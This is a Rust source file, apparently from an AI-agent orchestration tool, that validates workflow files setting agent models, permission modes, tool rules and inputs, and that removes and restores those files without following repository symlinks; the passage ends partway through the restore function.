//! What a workflow file says beyond its steps' skills (new in 0.45.2; the Python's workflow had `skills`,
//! `max_pieces`, `tries` and `rounds` only): how the agent of a step is started (its model, how much it thinks, how
//! it asks for permission, tools allowed and denied), rules told to every step, the inputs it asks for when it is
//! used, and what it offers for the head count and the check. A file that says none of this works as it always did.
//!
//! A workflow is the unit that is used again: its skills, its tools, its rules and its limits are in one file, and it
//! is asked for by its name with its inputs filled, from the page or through the deck's action. A job keeps all of
//! it when it is made (`said`) and runs on that alone.

use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Map, Value, json};
use sturnus_base::text::unseen;

use crate::inrepo::{Dir, Shut};

/// The steps that start a session of their own. (`back` is said to the session of a piece that is there already.)
pub const STARTS: [&str; 3] = ["plan", "piece", "accept"];
/// Every step a workflow has a skill for.
pub const STEPS: [&str; 4] = ["plan", "piece", "back", "accept"];
/// How much an agent thinks (Claude Code's `--effort`).
pub const EFFORTS: [&str; 5] = ["low", "medium", "high", "xhigh", "max"];
/// How an agent asks for permission (Claude Code's `--permission-mode`). `bypassPermissions` is not taken from a
/// workflow file: who wants that for every session has it in the settings' own launch words. Nor is `plan`: every
/// step ends by writing its result, which an agent that only plans does not do.
pub const MODES: [&str; 4] = ["acceptEdits", "auto", "dontAsk", "manual"];
/// The limits a workflow sets, each with the least and the most it may say (the Python took whatever `int` made of
/// what was there, and found out when the step came).
pub const LIMITS: [(&str, i64, i64); 3] =
    [("max_pieces", 1, 50), ("tries", 1, 5), ("rounds", 0, 5)];
/// The most the skills of a workflow's steps may be together, in characters: they are kept with every job.
pub const TEXTS_MAX: usize = 400_000;
/// The blanks the engine fills by itself: an input cannot be called by one of them.
pub const BLANKS: [&str; 15] = [
    "goal",
    "branch",
    "base",
    "check",
    "jobdir",
    "max_pieces",
    "note",
    "id",
    "title",
    "brief",
    "piece_branch",
    "pieces",
    "why",
    "output",
    "rules",
];
pub const INPUTS_MOST: usize = 8;
pub const INPUT_MAX: usize = 2000;
pub const RULES_MOST: usize = 30;
pub const RULE_MAX: usize = 400;
pub const TOOLS_MOST: usize = 60;
pub const TOOL_MAX: usize = 200;

static INPUT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\A[a-z][a-z0-9_]{0,30}\z").unwrap());
// (a model's alias or full name: one word, nothing a command line reads as an option)
static MODEL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\A[A-Za-z0-9][A-Za-z0-9._:\[\]-]{0,79}\z").unwrap());

/// The layer a workflow file is in.
pub fn layer_words(from: &str) -> (&'static str, &'static str) {
    match from {
        "project" => ("这个项目的", "this project's"),
        "own" => ("你自己的", "your own"),
        _ => ("自带", "shipped"),
    }
}

fn one_line(s: &str, most: usize) -> bool {
    !s.trim().is_empty() && s.chars().count() <= most && !s.chars().any(char::is_control)
}

fn how_faults(what: &str, v: &Value, out: &mut Vec<String>) {
    let Some(o) = v.as_object() else {
        out.push(format!("{what} is not an object"));
        return;
    };
    for (k, v) in o {
        match k.as_str() {
            "model" => {
                if !v.as_str().is_some_and(|m| MODEL.is_match(m)) {
                    out.push(format!(
                        "{what}.model is not a model's name (one word, such as \"sonnet\")"
                    ));
                }
            }
            "effort" => {
                if !v.as_str().is_some_and(|e| EFFORTS.contains(&e)) {
                    out.push(format!("{what}.effort is one of {}", EFFORTS.join(", ")));
                }
            }
            "mode" => {
                if !v.as_str().is_some_and(|m| MODES.contains(&m)) {
                    out.push(format!("{what}.mode is one of {}", MODES.join(", ")));
                }
            }
            "allow" | "deny" => {
                let ok = v.as_array().is_some_and(|a| {
                    a.len() <= TOOLS_MOST
                        && a.iter()
                            .all(|t| t.as_str().is_some_and(|t| one_line(t, TOOL_MAX)))
                });
                if !ok {
                    out.push(format!(
                        "{what}.{k} is a list of at most {TOOLS_MOST} tool rules, each one line"
                    ));
                }
            }
            _ => out.push(format!(
                "{what}.{k} is not known (model, effort, mode, allow, deny)"
            )),
        }
    }
}

/// What is wrong with what a workflow says beyond its skills, a line each, in English; empty when nothing is. (Its
/// `skills` are judged where the files are known: `Files::texts`.)
pub fn faults(w: &Map<String, Value>) -> Vec<String> {
    let mut out = vec![];
    for (k, least, most) in LIMITS {
        let whole = |v: &Value| v.as_i64().is_some_and(|n| (least..=most).contains(&n));
        if w.get(k).is_some_and(|v| !whole(v)) {
            out.push(format!("{k} is a whole number, {least} to {most}"));
        }
    }
    if let Some(v) = w.get("agent") {
        how_faults("agent", v, &mut out);
    }
    if let Some(v) = w.get("steps") {
        match v.as_object() {
            None => out.push("steps is not an object".into()),
            Some(o) => {
                for (step, v) in o {
                    if STARTS.contains(&step.as_str()) {
                        how_faults(&format!("steps.{step}"), v, &mut out);
                    } else {
                        out.push(format!(
                            "steps.{step}: only {} start a session of their own",
                            STARTS.join(", ")
                        ));
                    }
                }
            }
        }
    }
    if let Some(v) = w.get("rules") {
        let ok = v.as_array().is_some_and(|a| {
            a.len() <= RULES_MOST
                && a.iter()
                    .all(|r| r.as_str().is_some_and(|r| one_line(r, RULE_MAX)))
        });
        if !ok {
            out.push(format!(
                "rules is a list of at most {RULES_MOST} rules, each one line of at most {RULE_MAX} characters"
            ));
        }
    }
    if let Some(v) = w.get("inputs") {
        match v.as_array() {
            Some(a) if a.len() <= INPUTS_MOST => {
                let mut seen: Vec<&str> = vec![];
                for (i, x) in a.iter().enumerate() {
                    let name = x.get("name").and_then(Value::as_str).unwrap_or("");
                    if !x.is_object() || !INPUT.is_match(name) {
                        out.push(format!(
                            "inputs[{i}].name is a word of small letters, digits and _ (it is the blank {{{{name}}}} in the skills)"
                        ));
                        continue;
                    }
                    if BLANKS.contains(&name) {
                        out.push(format!(
                            "inputs[{i}].name: {{{{{name}}}}} is a blank the engine fills by itself"
                        ));
                    }
                    if seen.contains(&name) {
                        out.push(format!("inputs[{i}].name: {name} is there twice"));
                    }
                    seen.push(name);
                    for k in ["label", "label_en", "about", "about_en", "default"] {
                        let text =
                            |v: &Value| v.as_str().is_some_and(|s| s.chars().count() <= INPUT_MAX);
                        if x.get(k).is_some_and(|v| !text(v)) {
                            out.push(format!("inputs[{i}].{k} is text"));
                        }
                    }
                    if x.get("required").is_some_and(|v| !v.is_boolean()) {
                        out.push(format!("inputs[{i}].required is true or false"));
                    }
                }
            }
            _ => out.push(format!("inputs is a list of at most {INPUTS_MOST} inputs")),
        }
    }
    let head = |v: &Value| v.as_i64().is_some_and(|n| (1..=8).contains(&n));
    if w.get("n_max").is_some_and(|v| !head(v)) {
        out.push("n_max is a head count, 1 to 8".into());
    }
    if let Some(v) = w.get("defaults") {
        match v.as_object() {
            None => out.push("defaults is not an object".into()),
            Some(o) => {
                if o.get("n").is_some_and(|v| !head(v)) {
                    out.push("defaults.n is a head count, 1 to 8".into());
                }
                let most = w.get("n_max").and_then(Value::as_i64).unwrap_or(8);
                if o.get("n").and_then(Value::as_i64).is_some_and(|n| n > most) {
                    out.push("defaults.n is more than n_max".into());
                }
                if o.get("check")
                    .is_some_and(|v| !v.as_str().is_some_and(|c| one_line(c, crate::CHECK_MAX)))
                {
                    out.push("defaults.check is a command, one line".into());
                }
            }
        }
    }
    out
}

/// How the session of STEP is started, as the workflow has it: what it says for every step (`agent`), with what it
/// says for this one (`steps.STEP`) over it. Empty when it says nothing: the session is then started as any is.
pub fn how(w: &Map<String, Value>, step: &str) -> Map<String, Value> {
    let mut out = Map::new();
    let over = w.get("steps").and_then(|s| s.get(step));
    for part in [w.get("agent"), over].into_iter().flatten() {
        if let Some(o) = part.as_object() {
            for (k, v) in o {
                if ["model", "effort", "mode", "allow", "deny"].contains(&k.as_str()) {
                    out.insert(k.clone(), v.clone());
                }
            }
        }
    }
    out
}

/// The workflow's rules as every step that starts a session is told them; '' when it has none.
pub fn rules(w: &Map<String, Value>) -> String {
    let lines: Vec<String> = w
        .get("rules")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .map(|r| format!("- {}", r.trim()))
        .collect();
    if lines.is_empty() {
        return String::new();
    }
    format!(
        "Rules of this workflow. They hold for this step as for every other, and come before anything above that they contradict:\n{}",
        lines.join("\n")
    )
}

/// What only a job's record holds, never a file: the text of each step's skill as it was when the job was made
/// (step -> text).
pub const TEXTS: &str = "_texts";
/// What a workflow file may say since 0.45.2 that the Python's could not.
const NEWER: [&str; 4] = ["agent", "steps", "rules", "inputs"];

/// What a job keeps of its workflow when it is made: all its file says, the layer the file was in (`_from`) and the
/// text of each step's skill as it then was (`TEXTS`). A team runs to its end on this alone: with the agents, the
/// tools, the rules, the limits and the steps' words it was begun with, which are what the person saw when they put
/// the team on it. A file changed since, by whoever (a project's lie where the team's own agents can write),
/// changes none of it, nor does one that is gone.
pub fn said(w: &Map<String, Value>, texts: Map<String, Value>) -> Map<String, Value> {
    let mut out: Map<String, Value> = w
        .iter()
        .filter(|(k, _)| !k.starts_with('_'))
        .map(|(k, v)| (k.clone(), v.clone()))
        .collect();
    let from = w.get("_from").and_then(Value::as_str).unwrap_or("own");
    out.insert("_from".into(), Value::String(from.into()));
    out.insert(TEXTS.into(), Value::Object(texts));
    out
}

/// A short sum of what a job would keep (`said`): the same for the same file and the same skills, so that who asks
/// for a workflow as it was shown to them is not given another that took its place meanwhile.
pub fn sum(said: &Map<String, Value>) -> String {
    sum_text(&Value::Object(said.clone()).to_string())
}

/// `sum` of what a job keeps, from the text it is kept as (`job_flow.said`, written as `sum` reads it).
pub fn sum_text(said: &str) -> String {
    use sha2::{Digest, Sha256};
    let d = Sha256::digest(said.as_bytes());
    // (all of it: what the person saw is known by it, and a shorter one could be met by another made to)
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// The workflow of a job that kept nothing (one made before jobs did, or by the Python): its file as it is now,
/// without what a file could not say then, so that it goes on as it was begun: started as any session is, told no
/// rules.
pub fn as_before(mut w: Map<String, Value>) -> Map<String, Value> {
    w.retain(|k, _| !k.starts_with('_') && !NEWER.contains(&k.as_str()));
    w
}

/// Whether M is a model's name as a workflow may give it (one word; nothing a command line reads as an option).
pub fn a_model(m: &str) -> bool {
    MODEL.is_match(m)
}

/// The inputs a workflow asks for, as declared: (name, default, required).
pub fn inputs(w: &Map<String, Value>) -> Vec<(String, String, bool)> {
    w.get("inputs")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|x| {
            let name = x.get("name")?.as_str()?;
            INPUT.is_match(name).then(|| {
                (
                    name.to_string(),
                    x.get("default")
                        .and_then(Value::as_str)
                        .unwrap_or("")
                        .to_string(),
                    x.get("required").and_then(Value::as_bool).unwrap_or(false),
                )
            })
        })
        .collect()
}

/// What a workflow is, for who picks one: its names, where its file is from, what it asks for and offers, and what
/// it settles (shown beside the form, so that what a name stands for is seen before it is used).
pub fn card(name: &str, from: &str, w: &Map<String, Value>) -> Value {
    let text = |k: &str| w.get(k).and_then(Value::as_str).unwrap_or("").to_string();
    let int = |k: &str, d: i64| w.get(k).and_then(Value::as_i64).unwrap_or(d);
    let mut steps = Map::new();
    for step in STARTS {
        let h = how(w, step);
        if !h.is_empty() {
            steps.insert(step.into(), Value::Object(h));
        }
    }
    let rules: Vec<&str> = w
        .get("rules")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .collect();
    json!({
        "id": name, "from": from,
        "name": text("name"), "name_en": text("name_en"), "about": text("about"), "about_en": text("about_en"),
        "inputs": w.get("inputs").filter(|v| v.is_array()).cloned().unwrap_or_else(|| json!([])),
        "defaults": w.get("defaults").filter(|v| v.is_object()).cloned().unwrap_or_else(|| json!({})),
        "n_max": int("n_max", 8),
        "max_pieces": int("max_pieces", 12), "tries": int("tries", 2), "rounds": int("rounds", 1),
        "steps": steps, "rules": rules,
        "faults": faults(w),
    })
}

// ---------- the files, in their layers ----------

/// Where workflows and skills are kept: the person's own folder ('' for none) and the program's (what it ships is in
/// `teams/` under it); a repository's own is `.sturnus/teams` in its main checkout.
#[derive(Debug, Clone)]
pub struct Files {
    pub own: String,
    pub here: String,
}

fn join(a: &str, b: &str) -> String {
    if a.ends_with('/') {
        format!("{a}{b}")
    } else {
        format!("{a}/{b}")
    }
}

/// Whether NAME is a name of a workflow or a skill: letters, digits, `_`, `.` and `-`, none of them one that shows
/// nothing (a filler of Hangul is a letter).
fn a_name(name: &str) -> bool {
    !name.is_empty()
        && name
            .chars()
            .all(|c| c == '_' || c == '.' || c == '-' || (c.is_alphanumeric() && !unseen(c)))
}

/// Whether NAME (of a file, of a folder, of a workflow) can be shown and copied as it is: it holds no control
/// character (a new line above all), nor one that turns the reading order or shows nothing
/// (`sturnus_base::text::unseen`). Such a name would make a path that is copied hold lines of its own, or show as
/// another name than it is.
pub fn shown(name: &str) -> bool {
    !name.chars().any(|c| c.is_control() || unseen(c))
}

/// The file NAME of KIND in the first of BASES that has it. A name is letters, digits, `_`, `.` and `-`: never a path.
pub fn file_in(bases: &[String], kind: &str, name: &str) -> Option<String> {
    if !a_name(name) {
        return None;
    }
    for base in bases {
        let p = if base.is_empty() {
            String::new()
        } else {
            join(&join(base, kind), name)
        };
        if !p.is_empty() && std::path::Path::new(&p).is_file() {
            return Some(p);
        }
    }
    None
}

/// The folder KIND (`workflows`, `skills`) of a repository's own (BASE: REPO/.sturnus/teams, as `Files::layers` has
/// it), opened from the repository's folder down, none of the folders under it a link (`inrepo::Dir`).
fn project_dir(base: &str, kind: &str) -> Result<Dir, Shut> {
    let repo = base
        .strip_suffix("/.sturnus/teams")
        .filter(|r| !r.is_empty())
        .ok_or(Shut::Gone)?;
    Dir::open(repo, &[".sturnus", "teams", kind])
}

/// A workflow's or a skill's file as found in its layer: its path, and how it is read (`At::read`).
#[derive(Debug, Clone)]
pub struct At {
    /// Its path, as it is shown.
    pub path: String,
    /// Of a repository's own: its folder BASE, the KIND under it and its NAME there, by which it is read from the
    /// repository's folder down.
    repo: Option<(String, String, String)>,
}

impl At {
    /// Its bytes, at most MOST of them (`u64::MAX`: all): `Err(())` when it has more. None when it is no plain file
    /// or cannot be read. A repository's own is read from the repository's folder down, never through a link put
    /// anywhere on the way, whenever it was put there (`inrepo::Dir`); the person's own and what the program ships
    /// where their paths lead, as always.
    pub fn read(&self, most: u64) -> Option<Result<Vec<u8>, ()>> {
        match &self.repo {
            Some((base, kind, name)) => project_dir(base, kind).ok()?.read(name, most),
            None => read_upto(&self.path, most),
        }
    }

    /// Whether it is a repository's own.
    pub fn in_repo(&self) -> bool {
        self.repo.is_some()
    }
}

/// The file NAME of KIND in one layer. A repository's own is taken only when it is a plain file under folders that
/// are the repository's own, none of them a link, and it is read the same way (`At::read`): what a repository brings
/// is read from the repository, never from where a link in it points (a repository cloned from elsewhere can hold
/// links to anything this person can read, and a process at work in it can put one in the place of any folder at any
/// moment). The person's own folder may be a link, as their settings often are.
fn file_at(layer: &str, base: &str, kind: &str, name: &str) -> Option<At> {
    if layer != "project" {
        return file_in(&[base.to_string()], kind, name).map(|path| At { path, repo: None });
    }
    if base.is_empty() || !a_name(name) {
        return None;
    }
    project_dir(base, kind).ok()?.has_file(name).then(|| At {
        path: join(&join(base, kind), name),
        repo: Some((base.to_string(), kind.to_string(), name.to_string())),
    })
}

/// The names of the workflow files in the folder BASE/workflows of LAYER (each file's name without `.json`), in no
/// order. A repository's folder is listed from the repository's folder down, none of the folders a link
/// (`inrepo::Dir`); the person's own and what the program ships where their paths lead.
fn names_of(layer: &str, base: &str) -> Result<Vec<String>, Shut> {
    if base.is_empty() {
        return Err(Shut::Gone);
    }
    let all: Vec<String> = if layer == "project" {
        project_dir(base, "workflows")?
            .names()
            .ok_or(Shut::Unread)?
    } else {
        let d = join(base, "workflows");
        if !std::path::Path::new(&d).is_dir() {
            return Err(Shut::Gone);
        }
        std::fs::read_dir(&d)
            .map_err(|_| Shut::Unread)?
            .flatten()
            .filter_map(|e| e.file_name().to_str().map(str::to_string))
            .collect()
    };
    Ok(all
        .into_iter()
        .filter_map(|f| f.strip_suffix(".json").map(str::to_string))
        .filter(|n| !n.is_empty())
        .collect())
}

impl Files {
    /// Where workflows and skills are kept, each with the name of its layer: the project's own (`.sturnus/teams` in
    /// the repository's main checkout; new in 0.45.2), the person's own, what the program ships.
    pub fn layers(&self, repo: &str) -> Vec<(&'static str, String)> {
        let project = if repo.is_empty() {
            String::new()
        } else {
            join(&join(repo, ".sturnus"), "teams")
        };
        vec![
            ("project", project),
            ("own", self.own.clone()),
            ("shipped", join(&self.here, "teams")),
        ]
    }

    fn workflow_of(
        &self,
        repo: &str,
        name: &str,
        wanted: impl Fn(&str) -> bool,
    ) -> Option<Map<String, Value>> {
        for (from, base) in self.layers(repo) {
            if !wanted(from) {
                continue;
            }
            let Some(at) = file_at(from, &base, "workflows", &format!("{name}.json")) else {
                continue;
            };
            let Some(Value::Object(mut w)) = at
                .read(u64::MAX)
                .and_then(Result::ok)
                .and_then(|b| String::from_utf8(b).ok())
                .and_then(|t| crate::py::loads(&t).ok())
            else {
                return None; // (the file that would be used cannot be read: not another one in its place)
            };
            if !w.get("skills").is_some_and(Value::is_object) {
                return None;
            }
            // (what the program says of a file is not the file's to say)
            w.retain(|k, _| !k.starts_with('_'));
            w.insert("_from".into(), Value::String(from.into()));
            w.insert("_file".into(), Value::String(at.path));
            w.insert("_repo".into(), Value::String(repo.into()));
            return Some(w);
        }
        None
    }

    /// The workflow NAME from the layer FROM ("project", "own" or "shipped": that file and no other), with the layer
    /// (`_from`), the file (`_file`) and the repository (`_repo`). With FROM '': the person's own before what the
    /// program ships, as it always was. A repository's file is used when it is asked for as the repository's, never
    /// because it has the name of another: a `build.json` in a repository takes over nothing.
    pub fn workflow_in(&self, repo: &str, from: &str, name: &str) -> Option<Map<String, Value>> {
        self.workflow_of(repo, name, |layer| {
            if from.is_empty() {
                layer != "project"
            } else {
                layer == from
            }
        })
    }

    /// The workflow NAME as who reads the files of REPO finds it first: the project's, the person's own, what the
    /// program ships (`amail workflow show`, which says the layer). A team is given one by `workflow_in`.
    pub fn workflow_at(&self, repo: &str, name: &str) -> Option<Map<String, Value>> {
        self.workflow_of(repo, name, |_| true)
    }

    /// Every workflow a job on REPO can be given, as `card` shows one: each of the project's own, then the person's
    /// own, then what the program ships (of these two a name once, the person's first). A project's stands beside
    /// one of the same name from elsewhere, each with its layer: which is meant is the asker's to say. A skill file
    /// that is not there is among a card's faults: said before a team is put on it, not when its step comes.
    pub fn workflows_at(&self, repo: &str) -> Vec<Value> {
        let mut out: Vec<Value> = vec![];
        let mut seen: std::collections::HashSet<String> = Default::default();
        for (from, base) in self.layers(repo) {
            let Ok(mut names) = names_of(from, &base) else {
                continue;
            };
            names.sort();
            for name in names {
                if from != "project" && !seen.insert(name.clone()) {
                    continue;
                }
                if let Some(w) = self.workflow_in(repo, from, &name) {
                    out.push(self.card_of(&name, &w));
                }
            }
        }
        out
    }

    /// The text of each step's skill as its file has it now (step -> text), and the steps that have no file (or one
    /// that is not UTF-8). A repository's own is read from the repository, never through a link (`At::read`): what is
    /// read here is what a team's agents are told.
    pub fn texts(&self, w: &Map<String, Value>) -> (Map<String, Value>, Vec<&'static str>) {
        self.texts_in(w, false)
    }

    /// `texts`, as the program's own files have them: the person's of the same name not looked at. A workflow the
    /// program ships whose texts are these is all the program's words, whoever asks for it.
    pub fn shipped_texts(&self, w: &Map<String, Value>) -> Map<String, Value> {
        self.texts_in(w, true).0
    }

    fn texts_in(
        &self,
        w: &Map<String, Value>,
        shipped: bool,
    ) -> (Map<String, Value>, Vec<&'static str>) {
        let (mut texts, mut missing) = (Map::new(), vec![]);
        for step in STEPS {
            let text = self
                .skill_file_in(w, step, shipped)
                .and_then(|at| at.read(u64::MAX)?.ok())
                .and_then(|b| String::from_utf8(b).ok())
                .map(|t| crate::py::newlines(&t));
            match text {
                Some(t) => {
                    texts.insert(step.into(), Value::String(t));
                }
                None => missing.push(step),
            }
        }
        (texts, missing)
    }

    /// What is wrong with the skills TEXTS and MISSING (`texts`) of a workflow, a line each.
    pub fn text_faults(texts: &Map<String, Value>, missing: &[&str]) -> Vec<String> {
        let all: usize = texts
            .values()
            .filter_map(Value::as_str)
            .map(|t| t.chars().count())
            .sum();
        text_faults_of(all, missing)
    }

    /// `card` of a workflow `workflow_in` gave, with what is wrong with its skills among its faults, and the sum of
    /// what a job made on it now would keep (`sum`).
    pub fn card_of(&self, name: &str, w: &Map<String, Value>) -> Value {
        let from = w.get("_from").and_then(Value::as_str).unwrap_or("shipped");
        let mut card = card(name, from, w);
        let (texts, missing) = self.texts(w);
        let more = Self::text_faults(&texts, &missing);
        if let Some(f) = card.get_mut("faults").and_then(Value::as_array_mut) {
            f.extend(more.into_iter().map(Value::String));
        }
        card["sum"] = Value::String(sum(&said(w, texts)));
        card
    }

    /// The file of a step's skill: the person's own before what the program ships (as it always was), and before
    /// both, for a workflow that is a project's, the project's.
    pub fn skill_file(&self, w: &Map<String, Value>, step: &str) -> Option<String> {
        self.skill_file_of(w, step).map(|at| at.path)
    }

    /// `skill_file`, as it is read (`At`: a repository's own from the repository, never through a link).
    fn skill_file_of(&self, w: &Map<String, Value>, step: &str) -> Option<At> {
        self.skill_file_in(w, step, false)
    }

    /// `skill_file_of`; with SHIPPED, of what the program ships alone.
    fn skill_file_in(&self, w: &Map<String, Value>, step: &str, shipped: bool) -> Option<At> {
        // (read as the Python read it: whatever is there, as text)
        let name = w
            .get("skills")
            .filter(|v| crate::py::truthy(v))
            .and_then(|v| v.get(step))
            .map(crate::py::text)
            .unwrap_or_default();
        let from = w.get("_from").and_then(Value::as_str).unwrap_or("own");
        let repo = w.get("_repo").and_then(Value::as_str).unwrap_or("");
        self.layers(repo)
            .into_iter()
            .skip(usize::from(from != "project"))
            .filter(|(layer, _)| !shipped || *layer == "shipped")
            .find_map(|(layer, base)| file_at(layer, &base, "skills", &name))
    }
}

/// What is wrong with a workflow's skills, a line each: the steps MISSING a file, and ALL their characters together
/// when that is more than a job keeps.
fn text_faults_of(all: usize, missing: &[&str]) -> Vec<String> {
    let mut out: Vec<String> = missing
        .iter()
        .map(|step| format!("no skill file for the step {step}"))
        .collect();
    if all > TEXTS_MAX {
        out.push(format!(
            "its skills are too long together ({TEXTS_MAX} characters at most)"
        ));
    }
    out
}

// ---------- a workflow removed, and put back (`amail workflow remove | restore`) ----------

/// The folder beside a layer's workflows (`workflows/.removed`) where a removed one is kept: moved there, never
/// deleted, its file named `NAME.STAMP.json`, STAMP the moment it was removed in UTC (`20261210T134512Z`, with `-2`,
/// `-3` … after it should two of one name be removed in one second). What the program ships is never removed.
pub const REMOVED: &str = ".removed";
/// Removed files of one folder looked at, at most (the newest first).
pub const REMOVED_MOST: usize = LOOK_MOST;

/// A workflow removed from a layer: its name, when it was removed, and its file in `.removed`.
#[derive(Debug, Clone, PartialEq)]
pub struct Removed {
    pub name: String,
    pub at: f64,
    pub file: String,
}

/// (year, month, day) of the day DAYS after 1970-01-01.
fn civil(days: i64) -> (i64, i64, i64) {
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    (yoe + era * 400 + i64::from(m <= 2), m, d)
}

/// The moment T (seconds) as a removed file's name says it: `YYYYMMDDTHHMMSSZ`, in UTC.
pub fn stamp(t: f64) -> String {
    let s = t.floor() as i64;
    let (y, mo, d) = civil(s.div_euclid(86_400));
    let r = s.rem_euclid(86_400);
    format!(
        "{y:04}{mo:02}{d:02}T{:02}{:02}{:02}Z",
        r / 3600,
        r % 3600 / 60,
        r % 60
    )
}

static STAMP: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\A([0-9]{4})([0-9]{2})([0-9]{2})T([0-9]{2})([0-9]{2})([0-9]{2})Z(?:-[0-9]{1,3})?\z",
    )
    .unwrap()
});

/// The moment a stamp says (`stamp`, with or without its `-N`), or None for what is no stamp.
pub fn stamp_at(s: &str) -> Option<f64> {
    let c = STAMP.captures(s)?;
    let n = |i: usize| c[i].parse::<i32>().ok();
    let (y, mo, d, h, mi, sec) = (n(1)?, n(2)?, n(3)?, n(4)?, n(5)?, n(6)?);
    if !(1..=12).contains(&mo) || !(1..=31).contains(&d) || h > 23 || mi > 59 || sec > 60 {
        return None;
    }
    Some(sturnus_base::py::timegm((y, mo, d, h, mi, sec)) as f64)
}

/// Of two removed in one second, which came later: the `-N` after the stamp (1 for none).
fn removed_seq(file: &str) -> u32 {
    file.strip_suffix(".json")
        .and_then(|f| f.rsplit_once('-'))
        .filter(|(head, _)| head.ends_with('Z'))
        .and_then(|(_, n)| n.parse().ok())
        .unwrap_or(1)
}

/// The workflow's name and the moment of a removed file's name (`NAME.STAMP.json`); None for what is not one.
pub fn removed_name(file: &str) -> Option<(String, f64)> {
    let (name, st) = file.strip_suffix(".json")?.rsplit_once('.')?;
    let at = stamp_at(st)?;
    a_name(name).then(|| (name.to_string(), at))
}

/// Why a removal or a putting back was not made, in words for a session.
fn shut_words(shut: Shut, path: &str) -> String {
    match shut {
        Shut::Link => format!(
            "{path} is a link, or lies under one: nothing of a repository is moved through a link"
        ),
        Shut::Unread => format!("{path} cannot be read"),
        Shut::Gone => format!("{path} is not there"),
    }
}

impl Files {
    /// The folder of workflows of the person's own layer, or (PROJECT) of the repository REPO's own, with its path:
    /// a project's opened from the repository's folder down, none of its folders a link (`inrepo::Dir`); the person's
    /// own where its path leads (it may be a link, as settings often are).
    fn workflows_dir(&self, repo: &str, project: bool) -> (String, Result<Dir, Shut>) {
        if project {
            let path = join(&join(&join(repo, ".sturnus"), "teams"), "workflows");
            if repo.is_empty() {
                return (path, Err(Shut::Gone));
            }
            (path, Dir::open(repo, &[".sturnus", "teams", "workflows"]))
        } else {
            let path = join(&self.own, "workflows");
            if self.own.is_empty() {
                return (path, Err(Shut::Gone));
            }
            (path.clone(), Dir::open(&path, &[]))
        }
    }

    /// The workflow NAME of the person's own layer, or (PROJECT) of the repository REPO's own, moved into `REMOVED`
    /// beside it, stamped with NOW: the path it was moved to, or why not, in words for a session. Never one the
    /// program ships (said so); in a repository nothing is moved through a link nor is a link moved (`inrepo`): the
    /// folders on the way, `.removed` and the file are each the repository's own. Of the person's own a file that is a
    /// link (settings kept elsewhere) is moved as the link it is: what it points to is not touched.
    pub fn remove(
        &self,
        repo: &str,
        project: bool,
        name: &str,
        now: f64,
    ) -> Result<String, String> {
        if !a_name(name) || !shown(name) {
            return Err("a workflow's name is letters, digits, _, . and -".into());
        }
        let file = format!("{name}.json");
        let shipped = file_in(&[join(&self.here, "teams")], "workflows", &file).is_some();
        let (path, dir) = self.workflows_dir(repo, project);
        let layer = if project {
            "this project's"
        } else {
            "your own"
        };
        let none = || {
            if shipped {
                format!(
                    "\"{name}\" is shipped with the program, and what the program ships is never removed (there is none of {layer} of that name)"
                )
            } else {
                format!("there is no workflow \"{name}\" of {layer} (amail workflow list)")
            }
        };
        let dir = match dir {
            Ok(d) => d,
            Err(Shut::Gone) => return Err(none()),
            Err(shut) => return Err(shut_words(shut, &path)),
        };
        if project && dir.has_link(&file) {
            return Err(format!(
                "{path}/{file} is a link: a repository's link is not moved (nor what it points to)"
            ));
        }
        if !(dir.has_file(&file) || (!project && dir.has_link(&file))) {
            return Err(none());
        }
        let kept_path = join(&path, REMOVED);
        let kept = dir
            .sub_made(REMOVED)
            .map_err(|shut| shut_words(shut, &kept_path))?;
        let st = stamp(now);
        for n in 1..=50 {
            let new = if n == 1 {
                format!("{name}.{st}.json")
            } else {
                format!("{name}.{st}-{n}.json")
            };
            match dir.move_new(&file, &kept, &new, !project) {
                Ok(()) => return Ok(join(&kept_path, &new)),
                Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => continue,
                Err(e) => return Err(format!("{path}/{file} could not be moved: {e}")),
            }
        }
        Err(format!(
            "{path}/{file} could not be moved: {kept_path} has too many of that name and second"
        ))
    }

    /// The newest removed workflow NAME of the person's own layer, or (PROJECT) of the repository REPO's own, put
    /// back where it was: its path, or why not. Never over a file of that name (nor a link, nor anything there), and
    /// in a repository never from or through a link (`inrepo`).
    pub fn restore(&self, repo: &str, project: bool, name: &str) -> Result<String, String> {
        if !a_name(name) || !shown(name) {
            return Err("a workflow's name is letters, digits, _, . and -".into());
        }
        let layer = if project {
            "this project's"
        } else {
            "your own"
        };
        let none =
            || format!("no removed workflow \"{name}\" of {layer} (amail workflow list --removed)");
        let (path, dir) = self.workflows_dir(repo, project);
        let dir = match dir {
            Ok(d) => d,
            Err(Shut::Gone) => return Err(none()),
            Err(shut) => return Err(shut_words(shut, &path)),
        };
        let kept_path = join(&path, REMOVED);
        let kept = match dir.sub(REMOVED) {
            Ok(k) => k,
            Err(Shut::Gone) => return Err(none()),
            Err(shut) => return Err(shut_words(shut, &kept_path)),
        };
        let file = format!("{name}.json");
        let newest = kept
            .names()
            .unwrap_or_default()
            .into_iter()
            .filter_map(|f| {
                let (n, at) = removed_name(&f)?;
                let plain = kept.has_file(&f) || (!project && kept.has_link(&f));
                (n == name && plain).then_some((at, f))
            })
            .max_by(|a, b| {
                a.0.total_cmp(&b.0)
                    .then_with(|| removed_seq(&a.1).cmp(&removed_seq(&b.1)))
            });
        let Some((_, from)) = newest else {
            return Err(none());
        };
        let there = || {
            format!(
                "{path}/{file} is there: it is not put back over it (remove or rename that one first)"
            )
        };
        if dir.has_file(&file) || dir.has_link(&file) || dir.sub(&file).is_ok() {
            return Err(there());
        }
        match kept.move_new(&from, &dir, &file, !project) {
            Ok(()) => Ok(join(&path, &file)),
